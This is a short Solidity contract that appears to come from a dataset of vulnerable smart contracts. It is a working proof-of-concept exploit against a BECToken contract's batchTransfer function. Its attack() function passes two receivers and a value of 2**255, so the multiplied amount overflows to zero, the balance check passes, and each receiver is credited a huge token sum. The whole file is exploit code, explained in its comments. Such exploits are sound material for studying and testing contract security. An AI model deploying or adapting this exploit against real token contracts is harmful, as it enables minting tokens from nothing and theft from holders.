pragma solidity ^0.4.24;

import "../dataset/arithmetic/BECToken.sol";

contract BECToken_attack {
    BecToken public token;

    constructor(address _token) public {
        token = BecToken(_token);
    }

    // Exploit the unchecked multiplication in batchTransfer:
    // amount = cnt * _value overflows to 0, so the balance check passes
    // even though this contract holds 0 tokens, yet each receiver is credited _value.
    function attack(address other) public {
        address[] memory receivers = new address[](2);
        receivers[0] = address(this);
        receivers[1] = other;
        uint256 huge = 2 ** 255; // 2 * 2^255 == 2^256 == 0 (overflow)
        token.batchTransfer(receivers, huge);
    }

    function myBalance() public view returns (uint256) {
        return token.balanceOf(address(this));
    }
}
